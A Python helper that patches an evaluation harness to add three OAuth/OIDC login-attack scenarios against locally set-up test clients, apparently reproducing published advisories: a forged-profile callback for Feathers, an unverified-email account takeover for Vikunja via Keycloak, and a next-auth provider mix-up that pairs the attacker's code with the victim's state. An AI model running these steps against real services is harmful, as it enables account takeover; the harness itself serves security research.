"""Loads monitors_eval.py (unchanged file) with three more scenario branches (mixup: next-auth, see monitors_eval_nextauth.py), inserted before the harness's existing
'code-injected' branch of one(); no other text of the file is changed:
  forged-profile (Feathers): the attacker's browser, which started no login, opens the Client's callback with a profile
    that names the victim's subject (the advisory's request; the Client then logs that user in).
  email-fallback (Vikunja): a local Vikunja account with the victim's email is registered through the Client's API (outside
    the capture); then the browser logs in at Keycloak as the attacker, whose unverified email claim is the victim's.
Everything else (run directories, log, run.json, redaction, the WPSE and Bulwark set-up) is the harness's own."""
import os, sys, types, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
PATH = os.path.join(HERE, 'monitors_eval.py')
ANCHOR = "            elif scenario == 'code-injected':"
BRANCH = ("            elif scenario == 'forged-profile':\n"
          "                goto(BASE + case['cb'] + '?' + urllib.parse.urlencode({'profile[sub]': forged_sub(), 'profile[email]': VICTIM}),\n"
          "                     'attacker opens the callback with a forged profile naming the victim')\n"
          "            elif scenario == 'email-fallback':\n"
          "                email_fallback_prepare(log)\n"
          "                start_login()\n"
          "                try:\n"
          "                    page.wait_for_selector('#kc-form-login', timeout=15000)\n"
          "                    page.fill('#username', ATTACKER); page.fill('#password', PW)\n"
          "                    with page.expect_navigation(wait_until='load', timeout=30000): page.click('#kc-login')\n"
          "                except Exception as e:\n"
          "                    log.append('attacker login at the IdP: ' + red(str(e).splitlines()[0]))\n"
          "                try: page.wait_for_load_state('networkidle', timeout=8000)\n"
          "                except Exception: pass\n"
          "            elif scenario == 'mixup':\n"
          "                goto(BASE + '/api/auth/signin/kc-a', 'victim starts the sign-in at provider kc-a')\n"
          "                try: st = urllib.parse.parse_qs(urllib.parse.urlparse(page.url).query).get('state', [None])[0]\n"
          "                except Exception: st = None\n"
          "                log.append('victim state of the kc-a login: ' + red(str(st)))\n"
          "                q, _ = attacker_callback(mixup_b(), log)\n"
          "                if q and st:\n"
          "                    qd = dict(urllib.parse.parse_qsl(q, keep_blank_values=True)); qd['state'] = st\n"
          "                    goto(BASE + mixup_b()['cb'] + '?' + urllib.parse.urlencode(qd), 'victim opens the kc-b callback with the attacker code and the kc-a state')\n")


def load():
    src = open(PATH).read()
    assert src.count(ANCHOR) == 1, 'anchor not unique'
    src = src.replace(ANCHOR, BRANCH + ANCHOR)
    mod = types.ModuleType('monitors_eval_ext'); mod.__file__ = PATH
    def forged_sub():
        """Subject of the victim's Keycloak account."""
        R = mod.R
        tok = R.setup_realm.admin()
        _, us = R.setup_realm.call('GET', f'/admin/realms/msc-study/users?username={mod.VICTIM}&exact=true', token=tok)
        return us[0]['id']
    def email_fallback_prepare(log):
        """Registers the victim's local account (Vikunja API, no proxy); the email is the one of setup_attacker.py."""
        import requests
        sys.path.insert(0, os.path.join(mod.UNSEEN, 'clients', 'vikunja')); import setup_attacker
        s = requests.Session(); s.trust_env = False
        r = s.post(mod.BASE + '/api/v1/register', json={'username': 'victim', 'email': setup_attacker.VICTIM_EMAIL,
                                                         'password': 'VictimLocal-' + os.urandom(4).hex()}, timeout=30)
        log.append(f'victim local account registered: HTTP {r.status_code}')
    def mixup_b():
        """The attacker's own sign-in at provider kc-b (its callback is the one delivered to the victim)."""
        return {'login': mod.BASE + '/api/auth/signin/kc-b', 'cb': '/api/auth/callback/kc-b'}
    mod.mixup_b = mixup_b
    mod.forged_sub = forged_sub
    mod.email_fallback_prepare = email_fallback_prepare
    exec(compile(src, PATH, 'exec'), mod.__dict__)
    return mod
